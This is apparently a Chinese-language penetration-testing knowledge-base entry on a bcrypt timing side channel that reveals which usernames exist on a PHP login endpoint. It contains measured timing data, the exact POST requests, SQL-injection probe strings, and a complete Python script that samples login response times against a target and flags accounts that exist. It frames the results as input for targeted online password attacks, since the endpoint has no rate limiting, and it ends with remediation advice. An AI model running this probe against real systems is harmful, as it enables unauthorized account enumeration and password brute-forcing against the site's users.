# PHP 登录接口 /login.php 用户名 bcrypt 时序侧信道 → 账号枚举

## 0. 与 KB 943 的区别（先看这条，别混用脚本）
| | 本条 | KB 943 |
|---|---|---|
| 入口 | `POST https://<TARGET>/login.php` | `POST https://<TARGET>/api/v1/auth/login` |
| 契约 | `application/x-www-form-urlencoded`，`username/password/fw` | `application/json`，需 `X-Console-Request: browser-v2` |
| 失败响应 | `302 Location: index.php?err=3<unixtime>&fw=` | `401 {"code":40111,"message":"invalid credentials"}` |
| 存在/不存在中位差 | ~240ms（320 vs 80） | ~75ms（104 vs 30） |

同一套「bcrypt 分支差分」原理，但请求契约与判据基线完全不同，脚本不可互换。

## 1. 现象
存在用户名与不存在用户名，**状态码、Location、响应正文逐字相同**，失败一律：

```http
HTTP/1.1 302 Found
Location: index.php?err=3<unixtime>&fw=
```

（`err=3` 后接 unix 时间戳，仅作缓存破坏，与用户存在性无关。`fw=` 为空也必须带。）

差异只出现在耗时：存在用户时服务端执行 bcrypt(口令)（cost≈10 级别），不存在用户时在进入口令比对前就返回。

## 2. 请求
```http
POST /login.php HTTP/1.1
Host: <TARGET>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Accept: text/html,application/xhtml+xml

username=admin&password=WrongPass123!&fw=
```

对照（只换 username）：
```
username=zzz_no_such_9182&password=WrongPass123!&fw=
```
**必须 `allow_redirects=False`**，一旦跟随 302 就量到了一次新请求，差异被抹平。

## 3. 实测数据（30 次/名，随机交错，间隔 30–50ms，丢弃首尾各 3 个样本）

| username | median | 说明 |
|---|---|---|
| admin | 310.7 ms | 基线组（存在） |
| administrator | ~78 ms | 不存在 |
| root | ~81 ms | 不存在 |
| zzz_no_such_9182（随机阴性基线） | ~83 ms | 不存在 |
| admin' OR '1'='1 | 79.8 ms | 不存在（且无 sleep 迹象） |

- 单用户重复测量：`admin` base 组 median=322.4ms、trimmed≈320ms；`admin' AND pg_sleep(1)-- -` median=97.6ms。
- 存在组最低 ~300ms，不存在组最高 ~103ms，**p25/p75 零重叠**，中位差 ~240ms。
- 所有失败响应均为 `302 / Location: index.php?err=3<unixtime>&fw=`，正文逐字相同。
- 连续失败：60+ 次 admin 错误口令全部 302 err=3，**无 429/403/锁定提示/验证码**，末次仍执行 bcrypt（~310ms）。

## 4. 判据 / 证伪条件
成立需同时满足：
1. 状态码、Location、正文逐字一致（先排除文案差分型 oracle）；
2. 存在组 p25 **大于** 不存在组 p75（零重叠）；
3. 中位数差 ≥50ms；
4. 随机阴性基线稳定在低位，两轮结论一致。

证伪：各 30 次采样中位数差 <15ms 或两组分布重叠 → 本条不成立（实测差 ~240ms）。

## 5. 通用探测器（按本条 form-urlencoded 契约）

```python
# -*- coding: utf-8 -*-
"""form-urlencoded 登录接口用户名存在性时序侧信道探测器

用法:
  python login_timing_user_enum_form.py https://TARGET/login.php admin,administrator,root,zzz_no_such_9182 30
  PROBE_PW 固定错误口令（默认 WrongPass123!），INTERVAL 请求间隔（默认 0.04s）
"""
import time, sys, os, json, random, statistics
import requests
requests.packages.urllib3.disable_warnings()

URL   = sys.argv[1] if len(sys.argv) > 1 else "https://TARGET/login.php"
USERS = (sys.argv[2] if len(sys.argv) > 2 else
         "admin,administrator,root,zzz_no_such_9182").split(",")
N     = int(sys.argv[3]) if len(sys.argv) > 3 else 30

PW       = os.environ.get("PROBE_PW", "WrongPass123!")
INTERVAL = float(os.environ.get("INTERVAL", "0.04"))

S = requests.Session()
S.trust_env = False            # 绕开本机代理/TUN
S.verify = False
S.headers.update({
    "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"),
    "Content-Type": "application/x-www-form-urlencoded",
    "Accept": "text/html,application/xhtml+xml",
})

def one(user):
    t0 = time.perf_counter()
    try:
        # allow_redirects=False 是硬要求，否则 302 跟随会抹平差异
        r = S.post(URL, data={"username": user, "password": PW, "fw": ""},
                   allow_redirects=False, timeout=20)
        dt = (time.perf_counter() - t0) * 1000
        return dt, r.status_code, r.headers.get("Location", "")[:80]
    except Exception as e:
        return (time.perf_counter() - t0) * 1000, -1, repr(e)[:80]

def robust(samples):
    s = sorted(samples); n = len(s)
    # 丢弃首尾各 ~10%（预热/网络离群）
    cut = s[max(0, int(n * 0.1)): max(1, int(n * 0.9))] or s
    return {"median": round(statistics.median(s), 1),
            "median_trim": round(statistics.median(cut), 1),
            "p25": round(s[n // 4], 1), "p75": round(s[(3 * n) // 4], 1),
            "min": round(min(s), 1), "max": round(max(s), 1), "n": n}

if __name__ == "__main__":
    data = {u: [] for u in USERS}
    sig  = {u: set() for u in USERS}

    for u in USERS:                      # 预热，丢弃（建连/DNS/TLS）
        one(u); time.sleep(0.1)

    order = []
    for _ in range(N):
        batch = USERS[:]; random.shuffle(batch)   # 随机交错，避免时间漂移偏袒某组
        order.extend(batch)

    for i, u in enumerate(order):
        dt, sc, loc = one(u)
        data[u].append(dt); sig[u].add((sc, loc))
        time.sleep(INTERVAL)
        if (i + 1) % 40 == 0:
            print("progress %d/%d" % (i + 1, len(order)), flush=True)

    res = {}
    for u in USERS:
        res[u] = robust(data[u])
        print(json.dumps({u: res[u], "signatures": sorted(sig[u])}, ensure_ascii=False),
              flush=True)

    items = sorted(res.items(), key=lambda kv: kv[1]["median"])
    base_name, base = items[0]
    print("\n=== VERDICT (baseline=%s median=%.1fms) ===" % (base_name, base["median"]))
    for name, r in items[1:]:
        delta = r["median"] - base["median"]
        overlap = not (r["p25"] > base["p75"])
        flag = "EXISTS?" if (delta >= 50 and not overlap) else "no-diff"
        print("%-28s median=%7.1f p25=%7.1f p75=%7.1f delta=%+7.1f overlap=%s -> %s"
              % (name, r["median"], r["p25"], r["p75"], delta, overlap, flag))

    fn = "timing_form_%d_n%d.json" % (int(time.time()), N)
    with open(fn, "w", encoding="utf-8") as f:
        json.dump({"raw": data, "stats": res}, f, ensure_ascii=False, indent=1)
    print("saved", fn)
```

## 6. 失败排查清单
- 跟随了 302 → 差异被一次新请求抹平；`allow_redirects=False`。
- 每次新建连接 → TLS 握手抖动大于分差；必须 `Session` 复用。
- 顺序发送 / 样本 <10 → 时间漂移系统性偏向某组；至少 30 次/名并随机交错。
- 忘带 `fw=` 或 `Content-Type` 不是 urlencoded → 后端走异常分支，量到别的耗时。
- 本机有 HTTP 代理 / TUN → 延迟被放大；`trust_env=False` 或 `curl --noproxy '*'`。
- 目标对不存在用户也跑 dummy bcrypt（正确修复）→ 两组趋同，手法失效。
- 出现 429/403 或耗时阶梯上升（WAF 惩罚延时）→ 立即停手，结论作废。

## 7. 后续利用与影响
- 零凭据、单发 ~0.1–0.3s 即可判定用户名是否存在 → 把盲口令爆破收敛为对已知账号的定向攻击。
- 本例确认 `admin` 存在（`administrator`/`root`/随机名均不存在），且该接口无验证码/无速率限制/无锁定（60+ 次失败全 302），枚举结果可直接转入在线口令攻击。
- 用户名侧注入未产生延时（`admin' AND pg_sleep(1)-- -` 走的是「用户不存在」快速分支），不能据此判 SQLi。
- 危害 medium：不直接泄露 PII，但显著提高后台弱口令成功率。

## 8. 修复建议
- 用户不存在时也执行一次固定 dummy hash 的 bcrypt，统一两条分支耗时；
- 登录失败统一返回、统一耗时；
- 加验证码 / 指数退避 / 账号级与 IP 级限速 / 失败锁定与告警；
- 监控同源批量用户名探测（大量不同 username、极低成功率）。